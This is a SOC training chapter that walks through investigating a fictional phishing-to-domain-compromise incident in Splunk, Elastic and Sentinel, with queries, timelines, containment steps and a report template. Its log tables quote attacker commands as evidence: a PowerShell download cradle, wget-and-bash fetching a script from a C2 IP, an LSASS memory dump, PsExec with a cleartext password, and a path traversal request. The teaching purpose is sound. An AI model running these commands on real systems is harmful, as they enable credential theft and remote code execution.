# Chapter 14 — Investigation Playbooks: Working the NovaTech Incident

Chapter 13 built the alarms. This chapter is the **analyst's job after an alarm fires**: triage, scope, a timeline, containment, and a report. You will solve the full NovaTech incident step by step in all three SIEMs. This is the chapter to rehearse before an interview. "Walk me through how you'd investigate X" is the most common L1 interview question.

---

## 14.1 The triage method (use it for every alert)

```
1. READ the alert      What fired? Which rule, which entities (user, host, IP)? Severity?
2. VALIDATE            Look at the raw events. Is the logic right? Is it a known false positive?
3. CONTEXT             Who is the user (role, VIP?), what is the host (server? DC?), is the IP internal, known, in TI?
4. SCOPE (pivot)       What else did this user/host/IP do ±1 h, ±24 h? Other hosts with the same IOC?
5. DECIDE              True positive / benign true positive / false positive. Escalate or close, with notes.
6. DOCUMENT            Timeline, evidence (queries + results), IOCs, actions taken, recommendation.
```

**Verdict words used in SOCs:**

| Verdict | Meaning | NovaTech example |
|---------|---------|------------------|
| **True positive (TP)** | Malicious, rule worked | Word → encoded PowerShell on WS-ANITA |
| **Benign true positive (BTP)** | Rule logic is right, but the activity is allowed | Rahul's `disk_report.ps1` with `-ExecutionPolicy Bypass` |
| **False positive (FP)** | Rule matched something it shouldn't | 4625 from `127.0.0.1` (users typing a wrong password at the lock screen) |
| **False negative (FN)** | Attack happened, no alert | The 192.0.2.66:4444 attempts, if you only alert on allowed traffic |

**The 5 W's to answer in every ticket:** *Who* (user/account), *What* (action, process, file), *When* (first/last seen, UTC), *Where* (host, IP, app), *How/Why* (technique, root cause).

---

## 14.2 Mini-playbooks by alert type

Use these as checklists. Each step is one query you already know from earlier chapters.

### Brute force / password spray
1. Count failures and **distinct users** by source IP (brute force = 1 user many passwords; spray = many users few passwords).
2. Is the source internal or external? In TI? Geo/ASN?
3. **Any success from that IP?** (the most important question) → 4624/`Accepted`/ResultType 0.
4. If yes: what did that session do next (processes, sudo, new users, outbound connections)?
5. Contain: block the IP, reset/lock the account, close the exposed service, enforce MFA/keys.

### Phishing → malware execution
1. Parent-child chain from the Office app (4688/Sysmon 1).
2. Decode the command line (base64 → `IEX (New-Object Net.WebClient)...`).
3. Network: DNS queries and connections from the host right after execution.
4. Files dropped (Sysmon 11), persistence (Sysmon 13 Run keys, 4698 scheduled tasks, 7045 services).
5. Scope: same file hash, domain or IP on other hosts? Same email to other users?
6. Contain: isolate the host, block the domain/IP/hash, reset the user's password and **revoke sessions**.

### Suspicious sign-in (impossible travel / unfamiliar location)
1. Compare with the user's normal IP/city/device/app (baseline).
2. Was MFA satisfied? Interactive or token/session reuse?
3. What did the session access (mailbox rules, SharePoint downloads)?
4. Contain: revoke refresh tokens, reset the password, review MFA methods, check mailbox forwarding rules.

### Data exfiltration
1. Bytes out by host vs that host's baseline. Destination IP/domain reputation.
2. Which process made the connection (Sysmon 3)? Which user?
3. What data was staged before (archives, `Compress-Archive`, `7z`, `rar`)?
4. Contain: block the destination, isolate the host, start the legal/DPDP breach-notification process if personal data is involved.

### Web attack
1. Status codes from the attacker IP: only 404/403 = noise; **200 on an attack URL = success**.
2. Response size of the "successful" request (2,847 bytes of `/etc/passwd` = data returned).
3. Did the same IP touch the server any other way (SSH, new outbound connections from the web server)?
4. Contain: WAF rule, patch the vulnerable code, rotate secrets that were readable.

---

## 14.3 The NovaTech incident, start to finish

**Scenario:** It is 2026-03-11, 11:35 UTC (17:05 IST). Several alerts fire from Chapter 13: **D10 large upload** from 10.10.2.21 and **D13 TI match** on 192.0.2.50. You are the L1 analyst on shift.

### Step 1: Who is 10.10.2.21?

```spl
| inputlookup assets.csv | search ip="10.10.2.21"
```
```esql
FROM novatech-assets | WHERE ip == "10.10.2.21"
```
```kql
Assets | where ip == "10.10.2.21"
```
**Result:** WS-ANITA, Finance laptop, owner anita.sharma, criticality medium. A Finance user moving 1.72 GB to an unknown external IP is not normal.

### Step 2: Validate the alert with the raw firewall events

```spl
index=network sourcetype=novatech:fw src_ip=10.10.2.21 dst_ip=192.0.2.80
| stats count min(_time) AS first max(_time) AS last sum(bytes_out) AS bytes_out BY dst_ip dst_port
| eval first=strftime(first,"%H:%M:%S"), last=strftime(last,"%H:%M:%S"), GB=round(bytes_out/1024/1024/1024,2)
```
```esql
FROM novatech-firewall
| WHERE source.ip == "10.10.2.21" AND destination.ip == "192.0.2.80"
| STATS conns = COUNT(*), first = MIN(@timestamp), last = MAX(@timestamp), bytes_out = SUM(source.bytes) BY destination.ip, destination.port
```
```kql
CommonSecurityLog
| where SourceIP == "10.10.2.21" and DestinationIP == "192.0.2.80"
| summarize Conns = count(), First = min(TimeGenerated), Last = max(TimeGenerated), BytesOut = sum(SentBytes) by DestinationIP, DestinationPort
```

| dst | port | conns | first | last | bytes_out |
|-----|-----:|------:|-------|------|----------:|
| 192.0.2.80 | 443 | 12 | 11:20 | 11:32 | 1,842,099,808 (≈1.72 GB) |

**Verdict so far: true positive, escalate as a probable data breach.** Now work out *how it started*.

### Step 3: Go back in time on the host (process tree)

```spl
index=windows host=WS-ANITA (sourcetype=novatech:sysmon EventID IN (1,11,13,22)) earliest="03/11/2026:09:00:00" latest="03/11/2026:11:00:00"
| eval detail = coalesce(CommandLine, TargetFilename, TargetObject, QueryName)
| table _time EventID ParentImage Image detail
| sort _time
```
```esql
FROM novatech-sysmon
| WHERE host.name == "WS-ANITA" AND @timestamp >= "2026-03-11T09:00:00Z" AND @timestamp < "2026-03-11T11:00:00Z"
  AND event.code IN ("1", "11", "13", "22")
| KEEP @timestamp, event.code, process.parent.name, process.name, process.command_line
| SORT @timestamp
```
```kql
Sysmon_CL
| where Computer == "WS-ANITA" and TimeGenerated between (datetime(2026-03-11 09:00) .. datetime(2026-03-11 11:00))
| where EventID in (1, 11, 13, 22)
| extend Detail = coalesce(CommandLine, TargetFilename, TargetObject, QueryName)
| project TimeGenerated, EventID, ParentImage, Image, Detail
| order by TimeGenerated asc
```

Key rows (trimmed):

| Time | ID | What |
|------|---:|------|
| 09:12:31 | 1 | `WINWORD.EXE` opens `Invoice_March_2026.docm` (macro-enabled) |
| 09:12:44 | 1 | WINWORD → `powershell.exe -nop -w hidden -enc SQBFAFgA...` |
| 09:12:45 | 22 | DNS query `cdn-update-svc.com` → 192.0.2.50 |
| 09:12:50 | 11 | File created `C:\Users\anita.sharma\AppData\Roaming\svchost-upd.exe` |
| 09:13:02 | 1 | `svchost-upd.exe` runs (fake name, wrong folder; real svchost lives in System32) |
| 09:13:05 | 13 | Run key `MSUpdate` → persistence |
| 09:40:02–09:40:53 | 1 | `cmd` → `whoami /all`, `net user /domain`, `net group "Domain Admins" /domain`, `nltest`, `ipconfig`, `systeminfo` |
| 10:05:12 | 1, 10 | `rundll32 comsvcs.dll, MiniDump 724 C:\Users\Public\lsass.dmp full` + LSASS access `0x1FFFFF` |
| 10:05:14 | 11 | `C:\Users\Public\lsass.dmp` written |
| 10:29:50 | 1 | `PsExec.exe \\WIN-FS01 -u NOVATECH\admin.it -p Summer2026! -accepteula cmd.exe` (password in clear text on the command line!) |
| 10:50:20 | 1 | `schtasks /create /tn \Microsoft\Windows\UpdateCheck ... /sc onlogon` |

**Decode the PowerShell** (Chapter 9): `IEX (New-Object Net.WebClient).DownloadString('http://cdn-update-svc.com/a.ps1')`, a classic download cradle.

**Root cause:** a phishing document with a macro (T1566.001 → T1204.002 → T1059.001).

### Step 4: Follow the stolen credentials (lateral movement)

The LSASS dump gave the attacker `admin.it` (Rahul's admin account, which had logged on to WS-ANITA before for IT support). Now follow `admin.it`:

```spl
index=windows sourcetype=novatech:winsec (TargetUserName="admin.it" OR SubjectUserName="admin.it" OR EventID=7045) earliest="03/11/2026:10:00:00"
    EventID IN (4648, 4624, 4672, 4720, 4728, 4688, 7045, 1102)
| table _time host EventID SubjectUserName TargetUserName IpAddress LogonType ServiceName CommandLine
| sort _time
```
```esql
FROM novatech-windows
| WHERE @timestamp >= "2026-03-11T10:00:00Z"
  AND (user.name == "admin.it" OR winlog.event_data.SubjectUserName == "admin.it")
| KEEP @timestamp, host.name, event.code, winlog.event_data.SubjectUserName, user.name, source.ip, winlog.event_data.LogonType
| SORT @timestamp
```
```kql
SecurityEvent
| where TimeGenerated >= datetime(2026-03-11 10:00)
| where TargetUserName == "admin.it" or SubjectUserName == "admin.it" or TargetAccount has "admin.it"
| project TimeGenerated, Computer, EventID, SubjectUserName, TargetUserName, IpAddress, LogonType, CommandLine
| order by TimeGenerated asc
```
(In the KQL lab, the 7045 lives in the `Event` table: see D8 in Chapter 13. ES|QL: add `OR event.code == "7045"`.)

| Time | Host | Event | Meaning |
|------|------|------:|---------|
| 10:29:51 | WS-ANITA | 4648 | anita's session uses **explicit credentials** of admin.it → WIN-FS01 |
| 10:30:05 | WIN-FS01 | 4624 type 3 (NTLM) from 10.10.2.21 + 4672 | admin.it logs on over the network with admin rights |
| 10:30:07 | WIN-FS01 | 7045 | Service `PSEXESVC` installed (PsExec) |
| 10:30:45 | WIN-FS01 | 4688 | `Compress-Archive -Path D:\Shares\Finance -DestinationPath C:\Users\Public\fin.zip` (**staging** for exfil) |
| 10:41:10 | WIN-DC01 | 4624 type 3 from **10.10.2.21** + 4672 | admin.it on the **domain controller** from Anita's laptop |
| 10:42:30 | WIN-DC01 | 4720 | New user `helpdesk.temp` |
| 10:42:55 | WIN-DC01 | 4728 | `helpdesk.temp` added to **Domain Admins** |
| 11:24:33 | WIN-DC01 | 4624 type 3 from **10.10.2.22** | admin.it from WS-RAHUL. **Benign**: this is Rahul's normal admin work |
| 11:52:03 | WIN-FS01 | 1102 | Security log cleared by admin.it |

> **Interview tip:** the 11:24 row is a trap. Same account, same DC, but from **Rahul's own workstation**, which is his normal pattern (Day 1 baseline). The **source IP** separates the attacker from the real user. Always compare with the baseline before calling something malicious.

### Step 5: Network scope: C2, tunnelling, blocked attempts

```spl
index=network (src_ip=10.10.2.21 OR client_ip=10.10.2.21) earliest="03/11/2026:09:00:00"
| eval reg_domain = if(sourcetype="novatech:dns", mvjoin(mvindex(split(query,"."),-2,-1),"."), null())
| eval dest = coalesce(dst_ip, reg_domain)
| stats count sum(bytes_out) AS bytes_out values(action) AS action values(dst_port) AS ports BY sourcetype dest
| lookup threat_intel indicator AS dest OUTPUT threat
| where count>=5 OR isnotnull(threat)
| sort - count
```
```esql
FROM novatech-firewall
| WHERE source.ip == "10.10.2.21" AND @timestamp >= "2026-03-11T09:00:00Z" AND NOT CIDR_MATCH(destination.ip, "10.0.0.0/8")
| STATS conns = COUNT(*), bytes_out = SUM(source.bytes), actions = VALUES(event.action) BY destination.ip
| SORT conns DESC
| LIMIT 10
```
```kql
let Fw = CommonSecurityLog
    | where SourceIP == "10.10.2.21" and TimeGenerated >= datetime(2026-03-11 09:00) and not(ipv4_is_private(DestinationIP))
    | summarize Count = count(), BytesOut = sum(SentBytes), Actions = make_set(DeviceAction) by Dest = DestinationIP, Source = "firewall";
let Dns = DnsEvents
    | where ClientIP == "10.10.2.21" and TimeGenerated >= datetime(2026-03-11 09:00)
    | extend Dest = strcat_array(array_slice(split(Name, "."), -2, -1), ".")
    | summarize Count = count(), BytesOut = long(0), Actions = make_set(QueryType) by Dest, Source = "dns";
union Fw, Dns
| join kind=leftouter (ThreatIntel | project Dest = indicator, threat) on Dest
| where Count >= 5 or isnotempty(threat)
| order by Count desc
```

What you find (the exact rows depend on the threshold):

| Source | Destination | What | TI |
|--------|-------------|------|----|
| firewall | 192.0.2.50:443 | ~165 connections every ~60 s = **beacon** | C2 server |
| dns | cloudsync-dns.net | 300 TXT queries with random sub-domains = **DNS tunnel** | DNS tunnelling domain |
| firewall | 192.0.2.80:443 | 12 large uploads, 1.72 GB = **exfil** | Exfiltration endpoint |
| firewall | 192.0.2.66:4444 | 5 **denied** (second C2 channel, blocked) | not in TI |

> **192.0.2.66 is not in the TI feed.** You only find it by looking at all of the host's outbound traffic. This is why behaviour beats IOCs.

### Step 6: Identity: was the cloud account abused too?

```kql
SigninLogs
| where UserPrincipalName startswith "anita.sharma" and TimeGenerated >= datetime(2026-03-11)
| project TimeGenerated, IPAddress, City = tostring(LocationDetails.city), ResultType, AppDisplayName, UserAgent
| order by TimeGenerated asc
```
(SPL: `index=cloud UserPrincipalName="anita.sharma*" | table _time IPAddress LocationDetails.city ResultType AppDisplayName`. ES|QL: `FROM novatech-signin | WHERE user.name LIKE "anita.sharma*" | KEEP @timestamp, source.ip, source.geo.city_name, event.outcome, azure.signinlogs.app_display_name`.)

| Time | IP | City | Result | App |
|------|----|------|--------|-----|
| 03:00:11 | 198.51.100.200 | Frankfurt | 50126 | Exchange Online (part of the spray, **failed**) |
| 03:40:10 | 203.0.113.5 | Bengaluru | 0 | Exchange Online |
| 08:55:10 | 203.0.113.5 | Bengaluru | 0 | Teams |
| **09:48:30** | **192.0.2.77** | **Amsterdam** | 0 | Exchange Online |
| **09:49:30** | **192.0.2.77** | **Amsterdam** | 0 | **SharePoint Online** |
| **09:52:30** | **192.0.2.77** | **Amsterdam** | 0 | Exchange Online |
| 12:10:10 | 203.0.113.5 | Bengaluru | 0 | SharePoint Online |

Bengaluru 08:55 → Amsterdam 09:48 is **impossible travel**. The implant likely stole browser cookies/tokens, so the attacker logged in **without** the password spray working. Action: **revoke all sessions** (`Revoke-MgUserSignInSession`), reset the password, check mailbox rules and SharePoint access logs.

### Step 7: The second intrusion: web-prod-01 (Linux)

The TI match on 192.0.2.50 also shows **one connection from 10.10.3.10** (web-prod-01) at 02:26:10. That is a second, earlier intrusion with the same C2 infrastructure.

```spl
index=linux host=web-prod-01 earliest="03/11/2026:02:00:00" latest="03/11/2026:04:30:00"
    NOT "Failed password" NOT "Invalid user" NOT "Connection closed" NOT CRON
| table _time process _raw
```
```esql
FROM novatech-linux
| WHERE host.name == "web-prod-01" AND @timestamp >= "2026-03-11T02:00:00Z" AND @timestamp < "2026-03-11T04:30:00Z"
  AND process.name != "CRON" AND NOT message LIKE "*Failed password*" AND NOT message LIKE "*Invalid user*"
  AND NOT message LIKE "*Connection closed*"
| KEEP @timestamp, process.name, message
| SORT @timestamp
```
```kql
Syslog
| where Computer == "web-prod-01" and TimeGenerated between (datetime(2026-03-11 02:00) .. datetime(2026-03-11 04:30))
| where ProcessName != "CRON" and SyslogMessage !has "Failed password" and SyslogMessage !has "Invalid user" and SyslogMessage !has "Connection closed"
| project TimeGenerated, ProcessName, SyslogMessage
```

| Time | Event |
|------|-------|
| 02:10–02:24 | 120 failed passwords from 198.51.100.77 (one every ~7 s in the log; 40 TCP connections at the firewall, every 22 s) |
| 02:24:51 | `Accepted password for deploy from 198.51.100.77` |
| 02:26:10 | `sudo wget http://192.0.2.50/x.sh -O /tmp/x.sh` (+ firewall allow web-prod-01 → 192.0.2.50:80) |
| 02:26:25 | `sudo /bin/bash /tmp/x.sh` |
| 02:27:02 | `useradd sysupdate` |
| 02:27:30 | `usermod -aG sudo sysupdate` (backdoor admin) |
| 02:28:05 | `crontab /tmp/cron.txt`: root crontab **replaced** (persistence) |
| 04:02:13 | `Accepted password for sysupdate from 198.51.100.77`: attacker returns via the backdoor |
| 05:30–05:41 | (nginx) Nikto → sqlmap → `../../../etc/passwd` 200 from 198.51.100.23 |

> The web attack (198.51.100.23) is **a different source IP** with no link to the SSH attacker in our data. Report it as a separate finding (successful path traversal = **vulnerability to fix**), and do not merge it into the APT story without evidence.

### Step 8: One unified timeline (the money query)

Analysts and interviewers love this query: everything about the incident's entities in one sorted table.

**Splunk** (`union` of sources by OR-ing them; `eval` builds one "what" column):

```spl
earliest="03/11/2026:00:00:00" latest="03/11/2026:13:00:00"
(
  (index=windows host IN ("WS-ANITA","WIN-FS01","WIN-DC01") EventID IN (1,10,13,4648,4720,4728,4698,7045,1102))
  OR (index=windows sourcetype=novatech:winsec EventID=4624 TargetUserName="admin.it" IpAddress="10.10.2.21")
  OR (index=linux host=web-prod-01 (ssh_result=Accepted OR process IN ("sudo","useradd","usermod","crontab")))
  OR (index=network sourcetype=novatech:fw (dst_ip=192.0.2.80 OR dst_ip=192.0.2.66 OR (dst_ip=192.0.2.50 dst_port=80)))
  OR (index=cloud IPAddress IN ("192.0.2.77"))
)
| eval what = case(
    sourcetype="novatech:sysmon", "sysmon ".EventID." ".coalesce(CommandLine, TargetObject, GrantedAccess),
    sourcetype="novatech:winsec", EventID." ".coalesce(CommandLine, ServiceName, MemberName, TargetUserName),
    sourcetype="linux_secure",    _raw,
    sourcetype="novatech:fw",     action." ".src_ip."→".dst_ip.":".dst_port." ".bytes_out,
    sourcetype="novatech:signin", "signin ".UserPrincipalName." from ".IPAddress)
| table _time host sourcetype what
| sort _time
```

**Elastic:** in **Security → Timelines**, create a timeline, add a KQL query (or drag entities from alerts) and **pin** the key events. Add notes on pinned events, then attach the timeline to a **case**. As a query:

```esql
FROM novatech-windows, novatech-sysmon, novatech-firewall, novatech-signin METADATA _index
| WHERE @timestamp >= "2026-03-11T09:00:00Z" AND @timestamp < "2026-03-11T13:00:00Z"
| WHERE host.name IN ("WS-ANITA", "WIN-FS01", "WIN-DC01") AND event.code IN ("1", "10", "13", "4648", "4720", "4728", "4698", "7045", "1102")
     OR destination.ip IN ("192.0.2.80", "192.0.2.66")
     OR source.ip == "192.0.2.77"
| EVAL what = COALESCE(process.command_line, user.name, TO_STRING(destination.ip))
| KEEP @timestamp, _index, host.name, event.code, what
| SORT @timestamp
```

**Sentinel (KQL):** `union` with a `project` that normalises each table to the same columns:

```kql
let Start = datetime(2026-03-11 00:00); let End = datetime(2026-03-11 13:00);
union
 (SecurityEvent | where TimeGenerated between (Start .. End)
     | where (Computer in ("WS-ANITA","WIN-FS01","WIN-DC01") and EventID in (4648, 4720, 4728, 4698, 1102))
          or (EventID == 4688 and Computer == "WS-ANITA" and SubjectUserName == "anita.sharma" and CommandLine has_any ("-enc", "MiniDump", "PsExec", "schtasks", "whoami", "net "))
          or (EventID == 4624 and TargetUserName == "admin.it" and IpAddress == "10.10.2.21")
     | project TimeGenerated, Host = Computer, Source = "Windows", What = strcat(EventID, " ", coalesce(CommandLine, MemberName, TargetUserName))),
 (Sysmon_CL | where TimeGenerated between (Start .. End) and Computer == "WS-ANITA" and EventID in (10, 13)
     | project TimeGenerated, Host = Computer, Source = "Sysmon", What = strcat(EventID, " ", coalesce(TargetObject, GrantedAccess))),
 (Event | where TimeGenerated between (Start .. End) and EventID == 7045
     | project TimeGenerated, Host = Computer, Source = "System", What = "7045 service installed (PSEXESVC)"),
 (Syslog | where TimeGenerated between (Start .. End) and Computer == "web-prod-01"
     | where SyslogMessage startswith "Accepted password" or ProcessName in ("sudo", "useradd", "usermod", "crontab")
     | project TimeGenerated, Host = Computer, Source = "Linux", What = SyslogMessage),
 (CommonSecurityLog | where TimeGenerated between (Start .. End)
     | where DestinationIP in ("192.0.2.80", "192.0.2.66") or (DestinationIP == "192.0.2.50" and DestinationPort == 80)
     | summarize TimeGenerated = min(TimeGenerated), Conns = count(), Bytes = sum(SentBytes) by SourceIP, DestinationIP, DestinationPort, DeviceAction
     | project TimeGenerated, Host = SourceIP, Source = "Firewall", What = strcat(DeviceAction, " → ", DestinationIP, ":", DestinationPort, " x", Conns, " bytes=", Bytes)),
 (SigninLogs | where TimeGenerated between (Start .. End) and IPAddress == "192.0.2.77"
     | project TimeGenerated, Host = "Entra ID", Source = "Sign-in", What = strcat(UserPrincipalName, " from ", IPAddress, " ", AppDisplayName))
| order by TimeGenerated asc
```

Notice that **every SIEM needs the same idea**: pick the incident's entities and IOCs, pull the relevant events from each source, **normalise them to a few columns**, and sort by time.

---

## 14.4 The investigation UIs (what you click in each SIEM)

| Task | Splunk ES | Elastic Security | Microsoft Sentinel |
|------|-----------|------------------|--------------------|
| Alert queue | **Mission Control / Incident Review** (findings, urgency, owner, status) | **Alerts** page (+ grouping by rule/host/user) | **Incidents** page (severity, owner, status, alerts inside) |
| Case management | Mission Control investigations, response plans | **Cases** (comments, attached alerts and timelines, push to Jira/ServiceNow) | Incident = case: comments, tasks, activity log |
| Visual graph | Asset/identity investigator (swim lanes) | **Analyzer** (process tree) + **Session view** (Linux) | **Investigation graph** (entities and related alerts) |
| Entity pages | **Asset & Identity** investigators, risk analysis | **Host / User** pages + entity risk scores | **Entity pages** (user, host, IP) + **UEBA** anomalies |
| Timeline | Investigation workbench timeline | **Timelines** (pin events, notes, EQL tab) | Incident **timeline** tab, **Hunting** bookmarks |
| Hunting | Search + ESCU hunting stories | **Timelines**, Discover, Hunting (Elastic) | **Hunting** queries, **livestream**, **notebooks** (Jupyter) |
| Response | Adaptive response / SOAR playbooks | Response actions (isolate host), connectors | Run playbook from the incident, automation rules |

**Sentinel incident workflow (what an L1 does):** open the incident → **Assign to me**, status **Active** → read the alerts and **Entities** → **Investigate** (graph) → run the related **hunting**/log queries → add **comments** with findings → **bookmark** key events → run a **playbook** (for example, block IP) or escalate to L2 → close with a **classification** (True positive: suspicious activity / Benign positive / False positive: incorrect alert logic / inaccurate data) and a closing comment.

---

## 14.5 Containment, eradication, recovery (NIST SP 800-61)

| Phase | NovaTech actions |
|-------|------------------|
| **Containment (short-term)** | Isolate WS-ANITA (EDR) and web-prod-01 (security group). Block 192.0.2.50/.80/.66/.77, 198.51.100.77/.23/.150/.200, `cdn-update-svc.com`, `cloudsync-dns.net` at the firewall/DNS/proxy. Disable `helpdesk.temp`, `sysupdate`. Reset `admin.it` (**twice** for krbtgt-style hygiene if a DC was touched), anita.sharma, deploy. Revoke Anita's Entra sessions. |
| **Eradication** | Remove `svchost-upd.exe`, Run key `MSUpdate`, scheduled task `\Microsoft\Windows\UpdateCheck`, PSEXESVC remnants, root crontab entry, `/tmp/x.sh`. Search all hosts for the hash `756e8254...847fdc` and the IOCs. Rebuild WS-ANITA and web-prod-01 from a clean image (preferred over cleaning). |
| **Recovery** | Restore from known-good backups, monitor the IOCs and the affected accounts closely for 30 days, re-enable access step by step. |
| **Lessons learned** | Block macros from the internet (GPO), remove direct internet RDP (203.0.113.20:3389), SSH **key-only** with no password logins, MFA + Conditional Access, LAPS + tiered admin model (no domain admin logons to workstations), Credential Guard/LSA protection, egress filtering, fix the path traversal bug, alerting on D1–D14. |

**India note:** under **CERT-In's 2022 directions**, many types of incidents (including data breaches and unauthorised access to systems) must be reported to CERT-In **within 6 hours** of noticing them, and logs must be kept for **180 days** in India. Personal-data breaches also fall under the **DPDP Act 2023** (notify the Data Protection Board and affected people). Interviewers in India like this point.

---

## 14.6 Writing the incident report

Keep it short and factual. Times in UTC (add IST in brackets if your SOC reports locally).

```markdown
# Incident INC-2026-0311-01: Phishing leading to domain compromise and data exfiltration

Severity: Critical      Status: Contained      Analyst: <you>      Opened: 2026-03-11 11:35 UTC

## Summary
On 2026-03-11 at 09:12 UTC, anita.sharma (Finance) opened a macro-enabled document that ran
encoded PowerShell and installed a C2 implant (svchost-upd.exe) on WS-ANITA. The attacker dumped
LSASS, used the stolen admin.it credentials to move to WIN-FS01 (PsExec) and WIN-DC01, created a
Domain Admin account (helpdesk.temp), staged the Finance share, and exfiltrated ~1.72 GB to
192.0.2.80 between 11:20 and 11:32. The Security log on WIN-FS01 was cleared at 11:52.
Separately, web-prod-01 was compromised at 02:24 via SSH brute force (deploy) using the same C2 (192.0.2.50).

## Timeline (UTC)
| Time | Host | Event | Evidence (query) |
| ...  | ...  | ...   | ...              |

## Impact
Finance share data (~1.72 GB) likely exfiltrated; domain admin compromised; 2 hosts compromised.

## IOCs
IPs: 192.0.2.50, 192.0.2.80, 192.0.2.66, 192.0.2.77, 198.51.100.77
Domains: cdn-update-svc.com, cloudsync-dns.net
File: svchost-upd.exe SHA256 756e8254...847fdc
Accounts: helpdesk.temp, sysupdate

## MITRE ATT&CK
T1566.001, T1204.002, T1059.001, T1547.001, T1053.005, T1087, T1003.001, T1550.002/T1021.002,
T1569.002, T1136, T1098, T1560, T1071.001, T1071.004, T1041, T1070.001, T1110.001, T1078

## Actions taken / Recommendations
(see 14.5)
```

---

## 14.7 Practice: 10 investigation drills on the dataset

Try each one in your SIEM of choice before checking the answer.

| # | Question | Answer |
|---|----------|--------|
| 1 | Which hosts talked to the C2 IP 192.0.2.50? | WS-ANITA (166 connections), web-prod-01 (1, wget at 02:26:10) |
| 2 | First time the C2 domain was resolved, and by which process? | 09:12:45, powershell.exe on WS-ANITA (Sysmon 22) |
| 3 | Which account did the attacker use to reach the DC, and from where? | admin.it, from 10.10.2.21 at 10:41:10 |
| 4 | What persistence was created on each compromised host? | WS-ANITA: Run key `MSUpdate` + scheduled task `UpdateCheck`. web-prod-01: user `sysupdate` in sudo + root crontab. Domain: `helpdesk.temp` in Domain Admins |
| 5 | Did the RDP brute force (Day 1) succeed? | No: 60 × 4625 from 198.51.100.150, no 4624 from that IP |
| 6 | Did the password spray succeed? | No: all 22 attempts from 198.51.100.200 failed. Anita's cloud abuse came from a **different** IP (192.0.2.77) |
| 7 | Which web attack succeeded? | Path traversal `/download?file=../../../etc/passwd` → 200, 2,847 bytes at 05:40:09 |
| 8 | Was the SSH brute force from other scanners successful? | No: .11, .180, .45, .99 only failed |
| 9 | What is suspicious-looking but benign? | Rahul's `-ExecutionPolicy Bypass` script, admin.it from WS-RAHUL, svc_backup type-5 logons, Karan from Mumbai, lock-screen typos from 127.0.0.1 |
| 10 | What was missed by TI and found only by behaviour? | 192.0.2.66 (blocked C2), 192.0.2.77 (token theft), 198.51.100.200 (spray) |

### Remember it

```
Triage:  read → validate raw events → context (asset/user/TI) → scope (pivot ±time) → verdict → document
Pivot on: user, host, IP, hash, domain, process. Always ask "any SUCCESS?" and "compared to baseline?"
Timeline: normalise each source to (time, host, source, what) and sort, in any SIEM
Report:   summary, timeline, impact, IOCs, MITRE, actions, recommendations
```
